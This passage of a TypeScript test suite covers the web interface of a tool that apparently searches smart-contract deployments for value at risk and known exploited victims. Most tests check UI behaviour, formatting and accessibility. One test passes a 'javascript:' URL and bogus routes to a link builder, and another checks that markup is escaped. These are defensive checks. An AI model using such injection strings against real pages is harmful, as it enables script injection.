  const f = featureDir();
  const log = hooksLog();
  const target = new HeldTarget();
  (globalThis as { __domTarget?: EventTarget }).__domTarget = target;
  f.write(
    'dom-gone',
    `const t = globalThis.__domTarget;
     listen(t, 'dom:ping', function (e) { globalThis.__hooks.push('gone ' + e.type + (this === t ? ' on its target' : '')); });
     export const off = listen(t, 'dom:pong', () => globalThis.__hooks.push('gone pong'));
     export const late = () => listen(t, 'dom:ping', () => globalThis.__hooks.push('gone, added once rolled back'));`,
  );
  f.write('dom-kept', `listen(globalThis.__domTarget, 'dom:ping', () => globalThis.__hooks.push('kept'));`);
  const gone = await f.load('dom-gone');
  await f.load('dom-kept');
  // The core's listener has an option: the function listen() returns must remove it with the same one.
  const offCore = lib.listen(target, 'dom:ping', () => log.push('core'), { capture: true });
  const ping = () => target.dispatchEvent(new Event('dom:ping'));
  ping();
  assert.deepEqual(log, ['gone dom:ping on its target', 'kept', 'core']);

  log.length = 0;
  lib.loader.disable('feature:dom-gone');
  gone.late(); // its code goes on after the rollback (a module that timed out still finishes loading)
  assert.equal(target.held.length, 5, 'nothing is removed before it would run');
  ping();
  assert.deepEqual(log, ['kept', 'core'], 'the rolled-back module is skipped, the listener it added once rolled back too');
  assert.equal(target.held.length, 3, 'and the listeners of it that would have run are off the target');
  ping();
  assert.deepEqual(log, ['kept', 'core', 'kept', 'core']);

  // Removing works as before: the rolled-back module's listener that has not run since, and the core's.
  gone.off();
  offCore();
  assert.deepEqual(target.held.map((h) => h.type), ['dom:ping'], "only the other module's listener is left");
  log.length = 0;
  ping();
  target.dispatchEvent(new Event('dom:pong'));
  assert.deepEqual(log, ['kept']);
});

test("listen(): a key a rolled-back module handles does nothing at all, not half of it (a '/' that navigates, then waits for the route to focus the form)", async () => {
  const f = featureDir();
  const log = hooksLog();
  const g = globalThis as { __keys?: EventTarget; __plainKeys?: EventTarget; __navigate?: (id: string) => void };
  g.__keys = new EventTarget();
  g.__plainKeys = new EventTarget();
  // The core renders the page and says so, as app.js's navigate() does ('dom:route' stands in for 'route').
  g.__navigate = (id) => lib.emit('dom:route', { id });
  f.write(
    'dom-keys',
    `const focusSearch = (how) => {
       globalThis.__hooks.push(how + ': navigates');
       const off = on('dom:route', (e) => {
         off();
         globalThis.__hooks.push(how + ': focuses the ' + e.id + ' form');
       });
       globalThis.__navigate('search');
     };
     listen(globalThis.__keys, 'keydown', () => focusSearch('listen'));
     globalThis.__plainKeys.addEventListener('keydown', () => focusSearch('addEventListener'));`,
  );
  await f.load('dom-keys');
  const press = (t: EventTarget) => t.dispatchEvent(new Event('keydown'));
  press(g.__keys);
  press(g.__plainKeys);
  assert.deepEqual(log, ['listen: navigates', 'listen: focuses the search form', 'addEventListener: navigates', 'addEventListener: focuses the search form']);

  log.length = 0;
  lib.loader.disable('feature:dom-keys');
  press(g.__keys);
  assert.deepEqual(log, [], 'with listen(), the key does nothing once its module is rolled back');
  // A plain listener still acts, but the route listener that would finish the job is the module's and is skipped: the
  // page changes and focus stays where it was (lib.js says so at loader.disable).
  press(g.__plainKeys);
  assert.deepEqual(log, ['addEventListener: navigates']);
});

test('the drawer opens the file named exactly after the contract, never its interface', () => {
  const c = { name: 'TokenERC721', files: [{ path: 'lib/openzeppelin/Ownable.sol', lib: '@openzeppelin/contracts' }] };
  const paths = ['contracts/interfaces/token/ITokenERC721.sol', 'contracts/token/TokenERC721.sol', 'lib/openzeppelin/Ownable.sol'];
  assert.equal(drawer.mainFile(paths, c), 1);
  assert.equal(drawer.mainFile(['contracts/interfaces/IPool.sol', 'lib/openzeppelin/Ownable.sol', 'contracts/Pool.sol'], { name: 'Vyper_contract', files: c.files }), 2, 'else the first plain file');
  assert.equal(drawer.mainFile(['contracts/interfaces/IPool.sol'], { name: 'X' }), 0, 'else the first file');
  assert.equal(drawer.mainFile(['Pool.vy'], { name: 'Pool' }), 0);
  assert.equal(drawer.mainFile([], c), null);
});

test('job log lines: the UTC ISO time becomes local time; old bare times are labelled UTC', () => {
  const t = new Date();
  const iso = `${t.toISOString().slice(0, 19)}Z`;
  const pad = (n: number) => String(n).padStart(2, '0');
  assert.equal(index.localLogLine(`${iso} fetched 3`), `${pad(t.getHours())}:${pad(t.getMinutes())}:${pad(t.getSeconds())} fetched 3`);
  assert.match(index.localLogLine('2020-01-02T03:04:05Z old'), /^2020-01-0[12] \d{2}:04:05 old$/, 'another day gets its date');
  assert.equal(index.localLogLine('23:08:35 legacy'), '23:08:35 UTC legacy');
  assert.equal(index.localLogLine('no time here'), 'no time here');
});

test("the Index page's discovery: Blockscout where it lists a chain, else Sourcify's keyless listing where it serves it, else why not", () => {
  const sfOn = { supported: true, enabled: true, blocked: null, newestMark: null, resumeAfter: null, backfill: null, pending: 0 };
  const eth = { id: 1, name: 'Ethereum', blockscout: { available: true, confirmed: true, via: 'public' }, sourcify: sfOn };
  assert.deepEqual([index.discoveryRoute(eth).ok, index.discoveryRoute(eth).label, index.discoveryRoute(eth).source], [true, 'available', 'blockscout']);
  // Base with the free key: PRO not confirmed there, Sourcify lists it.
  const base = { id: 8453, name: 'Base', blockscout: { available: true, confirmed: false, via: 'pro', note: "Base is not in Blockscout's free plan" }, sourcify: sfOn };
  const r = index.discoveryRoute(base);
  assert.deepEqual([r.ok, r.label, r.source], [true, 'via Sourcify', 'sourcify']);
  assert.match(r.why, /Blockscout may not list Base .*Sourcify's keyless listing serves this chain: every language/);
  // Refused outright (the plan's 402), Sourcify paused (its daily listing budget): neither, and both reasons.
  const polygon = {
    id: 137,
    name: 'Polygon PoS',
    blockscout: { available: false, kind: 'plan', reason: "Blockscout's free plan no longer includes Polygon PoS" },
    sourcify: { ...sfOn, blocked: "This install's daily budget of Sourcify listing pages is used up" },
  };
  const p = index.discoveryRoute(polygon);
  assert.deepEqual([p.ok, p.label, p.source], [false, 'needs a paid plan', 'blockscout']);
  assert.match(p.why, /free plan no longer includes Polygon PoS Sourcify: This install's daily budget/);
  // Sourcify turned off, or an older server without the field: Blockscout's word only.
  assert.deepEqual([index.discoveryRoute({ ...base, sourcify: { ...sfOn, enabled: false } }).label, index.discoveryRoute({ ...base, sourcify: undefined }).label], ['paid plan?', 'paid plan?']);
  assert.equal(index.discoveryRoute({ id: 10, name: 'OP', discovery: 'blocked' }).label, 'blocked');
  // The card's Sourcify line: its cursors and what waits for a check.
  assert.equal(index.sourcifyProgress({ sourcify: { ...sfOn, newestMark: '59999520', backfill: '59999240', pending: 3 } }), 'Sourcify: newest up to #59999520 · backfill below #59999240 · 3 waiting for a Sourcify check');
  assert.equal(index.sourcifyProgress({ sourcify: { ...sfOn, newestMark: '9', resumeAfter: '5', backfill: 'done' } }), 'Sourcify: newest: walk under way (down to #5) · backfill: complete');
  assert.equal(index.sourcifyProgress({ sourcify: sfOn }), 'Sourcify: not started');
  assert.equal(index.sourcifyProgress({ sourcify: { ...sfOn, supported: false } }), '');
});

test('counts read as English: one job, one verified source match, many of either', () => {
  const job = (status: string) => ({ id: status, status });
  assert.equal(index.jobsNote([]), '');
  assert.equal(index.jobsNote([job('done')]), 'last 1 job');
  assert.equal(index.jobsNote([job('done'), job('failed'), job('cancelled')]), 'last 3 jobs');
  assert.equal(index.jobsNote([job('running'), job('done')]), '1 job active · refreshing every 3 s');
  assert.equal(index.jobsNote([job('running'), job('queued')]), '2 jobs active · refreshing every 3 s');
  // plural() as the result summary and the contract drawer use it: irregular plurals, verbs that agree, thousands.
  assert.equal(lib.plural(1, 'verified source match', 'verified source matches'), '1 verified source match');
  assert.equal(lib.plural(39, 'verified source match', 'verified source matches'), '39 verified source matches');
  assert.equal(lib.plural(undefined, 'verified source match', 'verified source matches'), '0 verified source matches');
  assert.equal(lib.plural(1, 'deployment runs', 'deployments run'), '1 deployment runs');
  assert.equal(lib.plural(9800, 'contract'), '9,800 contracts');
});

test('the results summary names registered conditions by their label; screen readers get one sentence per search', () => {
  lib.store.set('features', {
    conditions: [
      { key: 'control', label: 'who controls it', fields: { control: { type: 'object' } } },
      { key: 'selectors', label: 'function selectors', fields: { selectors: {}, selectorsMode: {} } },
    ],
  });
  assert.deepEqual(search.conditionParts({ language: 'vyper', control: { owner: 'eoa' }, selectors: ['multicall(bytes[])', 'isTrustedForwarder(address)'], selectorsMode: 'all', unknownThing: 3 }), [
    'who controls it: owner eoa',
    'function selectors: selectors multicall(bytes[]), isTrustedForwarder(address); selectorsMode all',
    'unknownThing: 3',
  ]);
  assert.equal(
    search.resultSentence({ counts: { deployments: 500 }, totalUsd: 970_300_000, query: {}, warnings: ['x'], commitment: { id: '27b23763aaaaaaaa' } }),
    '500 deployments found, $970.3M at risk, 1 note, list 27b23763.',
  );
});

test('a total some values are missing from is a lower bound: the sentence says "at least" and how many values are incomplete', () => {
  const base = { counts: { deployments: 11 }, totalUsd: 0, query: {}, warnings: ['a', 'b', 'c', 'd'] };
  assert.equal(search.resultSentence({ ...base, settled: true, unsettled: {} }), '11 deployments found, $0 at risk, 4 notes.');
  // Every read unanswered on the 11 rows: "$0 at risk" would read as a measured zero.
  const all = { ...base, settled: false, unsettled: { '1': Array.from({ length: 11 }, (_, i) => `0x${String(i).padStart(40, '0')}`) } };
  assert.equal(search.resultSentence(all), '11 deployments found, at least $0 at risk (11 values incomplete), 4 notes.');
  assert.deepEqual(search.incompleteValues(all), { rows: 11 });
  // A result without the list (an older server), or whose incomplete rows are past the row limit: no count.
  assert.equal(search.resultSentence({ ...base, settled: false }), '11 deployments found, at least $0 at risk (some values incomplete), 4 notes.');
  assert.deepEqual(search.incompleteValues({ ...base, settled: false, unsettled: {} }), { rows: null });
  assert.equal(search.incompleteValues({ ...base, settled: false, query: { value: false } }), null, 'nothing valued: no bound to speak of');
  assert.equal(search.incompleteValues({ ...base }), null, 'a result that does not say (before `settled`) is taken as it is');
});

test("row badges after the contract name get a separator only screen readers hear (no 'Vyper_contractexploited')", () => {
  lib.store.set('victims', new Map([['1:0x9848482da3ee3076165ce6497eda906e66bb85c5', { label: 'pETH/ETH pool', exploitedAt: '2023-07-30' }]]));
  const col = lib.resultColumns().find((c: { id: string }) => c.id === 'contract');
  const out = String(col.render({ chainId: 1, address: '0x9848482da3ee3076165ce6497eda906e66bb85c5', name: 'Vyper_contract', role: 'deployment' }).s);
  assert.match(out, /Vyper_contract<\/a><span class="sr-only">, <\/span><span class="badge victim"/);
  assert.match(out, /<a class="rowlink" href="#\/contract\/1\/0x9848482da3ee3076165ce6497eda906e66bb85c5">Vyper_contract<\/a>/, 'the name is a link to the contract');
  const plain = String(col.render({ chainId: 1, address: '0x0000000000000000000000000000000000000001', name: 'Other', role: 'deployment' }).s);
  assert.ok(!plain.includes('sr-only'), 'no separator without a badge');
});

test('a row whose core value is incomplete says so next to its value, with the reason on hover', () => {
  const col = lib.resultColumns().find((c: { id: string }) => c.id === 'value');
  const row = { chainId: 1, address: '0x0000000000000000000000000000000000000002', totalUsd: 1200, tokenUsd: 0, topAssets: [] };
  assert.ok(!String(col.render(row).s).includes('value incomplete'));
  const out = String(col.render({ ...row, valueIncomplete: 'read' }).s);
  assert.match(out, /<span class="badge warn incomplete" title="A balance or supply read got no answer this time[^"]*">value incomplete<\/span>/);
  assert.match(String(col.render({ ...row, valueIncomplete: 'cap' }).s), /counts only up to what the contract holds/);
});

test("searchHref: a load-only link (run: false) carries run=0; the default link runs", () => {
  assert.match(lib.searchHref({ chains: [1] }), /^#\/search\?q=[A-Za-z0-9_-]+$/);
  assert.match(lib.searchHref({ chains: [1] }, { run: false, preset: 'p1' }), /^#\/search\?q=[A-Za-z0-9_-]+&run=0&preset=p1$/);
  assert.match(lib.searchHref({ chains: [1] }, { run: true }), /^#\/search\?q=[A-Za-z0-9_-]+$/);
});

test('a partial list (422) links the pages its reasons name: registered views only, each once, with their title', () => {
  // The bytecode feature's coverage reason, as the integration check saw it under #qerror.
  const msg =
    'The list would be partial. Bytecode conditions: 5993 indexed contract(s) on Ethereum are not analyzed yet. Start the bytecode backfill on the Index page (#/index, job bytecode:backfill), with POST /api/bytecode/backfill, or with "bytecode backfill" on the CLI. Nothing was committed.';
  const list = [
    { id: 'search', title: 'Search' },
    { id: 'index', title: 'Index' },
  ];
  assert.deepEqual(search.namedViews(msg, list), [{ id: 'index', href: '#/index', title: 'Index' }]);
  assert.deepEqual(search.namedViews(`${msg} Again: #/index.`, list).length, 1, 'once');
  assert.deepEqual(search.namedViews('#/evil and #/index-ish and #/Index and javascript:#/index2', list), [], 'only the routes of views the app knows');
  assert.deepEqual(search.namedViews(msg).map((v: { id: string }) => v.id), ['index'], "the app's own registered views by default");
  const src = fs.readFileSync(path.join(REPO, 'web', 'views', 'search.js'), 'utf8');
  assert.match(src, /const pages = namedViews\(`\$\{e\.message\} \$\{reasons\}`\);/);
  assert.match(src, /html` <a class="link" href="\$\{p\.href\}">Open the \$\{p\.title\} page<\/a>`/);
});

test("no button in the app is disabled while it works: busy instead, so keyboard focus stays on it (the drawer's Index it now too)", () => {
  const files: string[] = [];
  const walk = (dir: string) => {
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      const p = path.join(dir, e.name);
      if (e.isDirectory()) walk(p);
      else if (e.name.endsWith('.js')) files.push(p);
    }
  };
  walk(path.join(REPO, 'web'));
  for (const f of files) assert.doesNotMatch(fs.readFileSync(f, 'utf8'), /\.disabled = true/, `${path.relative(REPO, f)} disables a control during a request`);
  const src = fs.readFileSync(path.join(REPO, 'web', 'drawer', 'contract.js'), 'utf8');
  assert.match(src, /if \(isBusy\(btn\)\) return;\n\s+const status = el\.querySelector\('\.index-status'\);/, 'a second press while it indexes does nothing');
  assert.match(src, /setBusy\(btn, true\);/);
  assert.match(src, /setBusy\(btn, false\);/, 'a failure makes it pressable again, where it is');
});

test('the break helpers put <wbr> only at word joints and escape the text; keepShort keeps a short address whole', () => {
  const r = (parts: unknown) => String(lib.html`${parts}`);
  assert.equal(r(lib.nameBreaks('ERC2771ContextUpgradeable')), 'ERC2771<wbr>Context<wbr>Upgradeable');
  assert.equal(r(lib.nameBreaks('my_func_Name')), 'my_<wbr>func_<wbr>Name');
  assert.equal(
    r(lib.idBreaks('solidity · inherits ERC2771Context | Ownable · fn transfer(address,uint256) · chains [1,10] · a/b')),
    'solidity · inherits ERC2771<wbr>Context |<wbr> Ownable · fn transfer(address,<wbr>uint256) · chains [1,10] · a/<wbr>b',
  );
  assert.equal(r(lib.idBreaks(null)), '');
  assert.equal(r(lib.nameBreaks('<b>x</b>Yz')), '&lt;b&gt;x&lt;/b&gt;Yz');
  assert.equal(r(lib.keepShort('Deployer 0x1234…abcd & co')), 'Deployer <span class="shortaddr">0x1234…abcd</span> &amp; co');
  assert.deepEqual(lib.splitAfter('aBcD', /[a-z](?=[A-Z])/g), ['a', 'Bc', 'D']);
});

test('web/: no regex lookbehind, which Safari before 16.4 cannot parse (every module importing the file would stop)', () => {
  const WEB = path.join(REPO, 'web');
  const hits = (fs.readdirSync(WEB, { recursive: true }) as string[])
    .map(String)
    .filter((f) => f.endsWith('.js'))
    .flatMap((f) => fs.readFileSync(path.join(WEB, f), 'utf8').split('\n').flatMap((l, i) => (/\(\?<[=!]/.test(l) ? [`${f}:${i + 1}`] : [])));
  assert.deepEqual(hits, []);
});
